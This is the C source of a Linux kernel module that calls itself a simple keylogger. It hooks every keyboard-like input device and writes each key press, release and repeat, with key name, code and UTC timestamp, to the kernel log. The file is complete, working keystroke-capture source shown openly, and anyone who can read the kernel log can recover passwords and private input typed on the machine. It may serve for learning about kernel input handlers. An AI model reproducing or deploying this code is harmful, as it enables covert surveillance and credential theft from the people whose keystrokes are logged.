
#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/miscdevice.h>
#include <linux/slab.h>
#include <linux/input.h>
#include <linux/time.h>
#include "keylogger.h"

#define DRIVER_DESC "Simple Keylogger Module"

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Jacob Park");
MODULE_DESCRIPTION(DRIVER_DESC);

static int kbdlog_connect(struct input_handler *handler, struct input_dev *dev,
			  const struct input_device_id *id)
{
	struct input_handle *handle;
	int error;

	handle = kzalloc(sizeof(struct input_handle), GFP_KERNEL);
	if (!handle)
		return -ENOMEM;

	handle->dev = dev;
	handle->handler = handler;
	handle->name = "kbdlog_handle";

	error = input_register_handle(handle);
	if (error)
		goto err_free_handle;

	error = input_open_device(handle);
	if (error)
		goto err_unregister_handle;

	printk(KERN_INFO pr_fmt("Connected device: %s (%s at %s)\n"),
	       dev_name(&dev->dev),
	       dev->name ?: "unknown",
	       dev->phys ?: "unknown");

	return 0;

err_unregister_handle:
	input_unregister_handle(handle);
err_free_handle:
	kfree(handle);
	return error;
}

// This table correctly matches keyboard-like devices
static const struct input_device_id kbd_ids[] = {
    {
        // We want to match on two criteria now
        .flags = INPUT_DEVICE_ID_MATCH_EVBIT | INPUT_DEVICE_ID_MATCH_KEYBIT,

        // The device MUST support general key events...
        .evbit = { BIT_MASK(EV_KEY) },

        // ...and it MUST support the 'A' key specifically.
        .keybit = { BIT_MASK(KEY_A) },
    },
    { } /* Terminating empty entry */
};
MODULE_DEVICE_TABLE(input, kbd_ids);

static void kbdlog_disconnect(struct input_handle *handle)
{
	printk(KERN_INFO pr_fmt("Disconnected device: %s\n"),
	       dev_name(&handle->dev->dev));

	input_close_device(handle);
	input_unregister_handle(handle);
	kfree(handle);
}

static void kbdlog_event(struct input_handle *handle, unsigned int type, unsigned int code, int value)
{
	if (type != EV_KEY)
    	return;
	struct timespec64 ts;
	long hour, min, sec;

	ktime_get_real_ts64(&ts);
	// Get seconds into the current day (assuming UTC)
	sec = ts.tv_sec % 86400;

	hour = (sec / 3600);
	min = (sec / 60) % 60;
	sec %= 60;

    const char *key_name = "Unknown";
    if (code < KEY_MAX && key_names[code]) {
        key_name = key_names[code];
    }

	const char *key_state;
    switch (value) {
        case 0:  key_state = "Released"; break;
        case 1:  key_state = "Pressed";  break;
        case 2:  key_state = "Repeated"; break;
        default: return;
    }

	printk(KERN_INFO "%02ld:%02ld:%02ld %s (%d) %s\n",
           hour, min, sec, key_name, code, key_state);

}

static struct input_handler kbdlog_handler = {
	.name = "kbdlog_handler",
	.event = kbdlog_event,
	.connect = kbdlog_connect,
	.disconnect = kbdlog_disconnect,
	.id_table = kbd_ids,
};

static int __init kbdlog_init(void) {
	printk(KERN_INFO "kbdlog module loaded\n");

	return input_register_handler(&kbdlog_handler);
}

static void __exit kbdlog_exit(void) {
	printk(KERN_INFO "kbdlog module unloaded\n");
	input_unregister_handler(&kbdlog_handler);
}

module_init(kbdlog_init);
module_exit(kbdlog_exit);